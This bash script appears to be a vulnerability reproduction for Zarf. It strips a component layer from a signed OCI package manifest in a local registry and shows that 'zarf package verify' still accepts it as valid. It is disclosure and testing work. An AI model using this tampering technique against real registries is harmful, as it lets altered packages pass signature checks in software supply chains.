#!/usr/bin/env bash
# Finding 1: `zarf package verify` (and pull/deploy loading) accepts an OCI
# package whose manifest is missing a component layer.
#
# Zarf decides a pull is "partial" by comparing the number of layers it
# wants with the number in the manifest. A manifest that simply omits a
# component's layer makes those numbers differ, so Zarf skips the checksum
# entries for the missing files and reports the package as valid, signature
# and all, even though no component was filtered out.
#
# Needs: docker, curl, jq, the official zarf v1.1.0 binary as $ZARF.
set -euo pipefail

ZARF=${ZARF:-zarf}
PORT=${PORT:-5055}
REG=localhost:$PORT
WORK=$(mktemp -d)
trap 'docker rm -f zarf-repro-reg >/dev/null 2>&1 || true; rm -rf "$WORK"' EXIT
cd "$WORK"

echo "== zarf $($ZARF version)"
docker rm -f zarf-repro-reg >/dev/null 2>&1 || true
docker run -d --rm --name zarf-repro-reg -p "$PORT:5000" registry:3 >/dev/null
until curl -sf "http://$REG/v2/" >/dev/null; do sleep 0.2; done

# A cosign key pair (password "pw").
docker run --rm -u "$(id -u)" -e COSIGN_PASSWORD=pw -v "$PWD:/k" -w /k \
  ghcr.io/sigstore/cosign/cosign:v2.6.1 generate-key-pair >/dev/null 2>&1

# A package with two required components, each carrying one file.
mkdir -p pkg/core pkg/extra
echo core-data >pkg/core/data.txt
echo extra-data >pkg/extra/data.txt
cat >pkg/zarf.yaml <<'EOF'
kind: ZarfPackageConfig
metadata:
  name: demo
  version: 0.0.1
  architecture: amd64
components:
  - name: core
    required: true
    files:
      - source: core/data.txt
        target: /tmp/demo/core.txt
  - name: extra
    required: true
    files:
      - source: extra/data.txt
        target: /tmp/demo/extra.txt
EOF
$ZARF package create pkg -o . --confirm --skip-sbom --signing-key cosign.key --signing-key-pass pw -l warn
TARBALL=$(ls zarf-package-demo-amd64-0.0.1.tar.zst)
$ZARF package publish "$TARBALL" "oci://$REG/pkgs" --plain-http -l warn

echo "== sanity: the untouched package verifies"
$ZARF package verify "oci://$REG/pkgs/demo:0.0.1" --key cosign.pub --plain-http -l warn && echo "verify exit 0"

# Rewrite the manifest without the 'extra' component's layer, and push it
# (with an index pointing at it) under a new tag. No blob is modified.
ACCEPT='application/vnd.oci.image.index.v1+json'
curl -sf -H "Accept: $ACCEPT" "http://$REG/v2/pkgs/demo/manifests/0.0.1" >index.json
MDIG=$(jq -r '.manifests[0].digest' index.json)
curl -sf -H 'Accept: application/vnd.oci.image.manifest.v1+json' "http://$REG/v2/pkgs/demo/manifests/$MDIG" >manifest.json
echo "== original layers:"; jq -r '.layers[].annotations["org.opencontainers.image.title"]' manifest.json
jq -c 'del(.layers[] | select(.annotations["org.opencontainers.image.title"]=="components/extra.tar"))' manifest.json >tampered.json
echo "== tampered layers:"; jq -r '.layers[].annotations["org.opencontainers.image.title"]' tampered.json
TDIG=sha256:$(sha256sum tampered.json | cut -d' ' -f1)
curl -sf -X PUT -H 'Content-Type: application/vnd.oci.image.manifest.v1+json' --data-binary @tampered.json \
  "http://$REG/v2/pkgs/demo/manifests/$TDIG" >/dev/null
jq -c --arg d "$TDIG" --argjson s "$(stat -c %s tampered.json)" '.manifests[0].digest=$d | .manifests[0].size=$s' index.json >tindex.json
curl -sf -X PUT -H "Content-Type: $ACCEPT" --data-binary @tindex.json \
  "http://$REG/v2/pkgs/demo/manifests/tampered" >/dev/null

echo "== BUG: verify of the package with a missing component layer"
if $ZARF package verify "oci://$REG/pkgs/demo:tampered" --key cosign.pub --plain-http -l warn; then
  echo "RESULT: verify exit 0 -- the package was reported valid although components/extra.tar is missing"
  BUG=1
else
  echo "RESULT: verify failed (expected behaviour)"
  BUG=0
fi

echo "== the definition Zarf returns still lists 'extra':"
$ZARF package inspect definition "oci://$REG/pkgs/demo:tampered" --plain-http -l warn | grep -A1 "name: extra" || true

echo "== contrast: pulling to a tarball, then verifying that tarball"
mkdir pulled
if $ZARF package pull "oci://$REG/pkgs/demo:tampered" -o pulled --plain-http --key cosign.pub -l warn; then
  echo "pull exit 0"
  $ZARF package verify pulled/*.tar.zst --key cosign.pub -l warn && echo "tarball verify exit 0" || echo "tarball verify FAILED (the same content is rejected once it is a tarball)"
else
  echo "pull failed"
fi
exit $((1 - BUG))
